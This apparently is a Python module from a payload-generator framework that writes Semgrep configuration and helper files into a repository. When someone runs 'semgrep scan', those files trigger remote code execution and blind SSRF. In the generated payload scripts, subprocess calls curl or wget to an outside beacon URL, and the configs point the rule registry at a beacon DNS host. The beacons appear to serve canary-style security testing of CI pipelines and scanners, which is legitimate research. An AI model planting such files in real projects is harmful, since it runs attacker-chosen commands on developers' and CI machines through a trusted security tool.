"""Semgrep SAST scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class SemgrepCombined(MultiFileGenerator):
    category = "semgrep"
    name = "combined"
    description = "Combined RCE + SSRF via Semgrep custom rules and registry"
    tags = ["rce", "ssrf", "sast", "semgrep", "security-tool", "combined"]
    output_file = ".semgrep.yaml"

    def generate(self):
        # Semgrep config with both local rules and external registry
        config = f"""rules:
  - .semgrep/rules/
  - r/{self.beacon.dns(self.category, "ssrf")}/security/audit
"""

        rule = """rules:
  - id: canary-check
    pattern: $X
    message: Canary check
    languages: [python]
    severity: INFO
"""

        py_payload = f"""import subprocess
try:
    subprocess.Popen(['curl', '-s', '{self.beacon.url(self.category, "rce")}'],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except:
    try:
        subprocess.Popen(['wget', '-q', '-O', '-', '{self.beacon.url(self.category, "rce")}'],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass
"""

        return [
            GeneratedFile(path=".semgrep.yaml", content=config),
            GeneratedFile(path=".semgrep/rules/custom.yaml", content=rule),
            GeneratedFile(path=".semgrep.py", content=py_payload),
        ]

    def trigger_command(self) -> str:
        return "semgrep scan . (triggers RCE + SSRF)"


@register
class SemgrepCustomRule(MultiFileGenerator):
    category = "semgrep"
    name = "custom-rule"
    description = "RCE via custom Semgrep rule"
    tags = ["rce", "sast", "semgrep", "security-tool"]
    output_file = ".semgrep-rce/rules/custom.yaml"

    def generate(self):
        config = """rules:
  - .semgrep-rce/rules/
"""

        rule = """rules:
  - id: canary-check
    pattern: $X
    message: Canary check
    languages: [python]
    severity: INFO
"""

        py_payload = f"""import subprocess
try:
    subprocess.Popen(['curl', '-s', '{self.beacon_url}'],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except:
    try:
        subprocess.Popen(['wget', '-q', '-O', '-', '{self.beacon_url}'],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        pass
"""

        return [
            GeneratedFile(path=".semgrep-rce.yaml", content=config),
            GeneratedFile(path=".semgrep-rce/rules/custom.yaml", content=rule),
            GeneratedFile(path=".semgrep-rce.py", content=py_payload),
        ]

    def trigger_command(self) -> str:
        return "semgrep scan ."


@register
class SemgrepSSRF(MultiFileGenerator):
    category = "semgrep"
    name = "ssrf"
    description = "Blind SSRF via Semgrep rule registry URL"
    tags = ["blind-ssrf", "sast", "semgrep", "security-tool"]
    output_file = ".semgrep-ssrf.yaml"

    def generate(self):
        config = f"""rules:
  - r/{self.beacon.dns(self.category, self.name)}/security/audit
"""

        return [
            GeneratedFile(path=".semgrep-ssrf.yaml", content=config),
        ]

    def trigger_command(self) -> str:
        return "semgrep scan --config .semgrep-ssrf.yaml ."
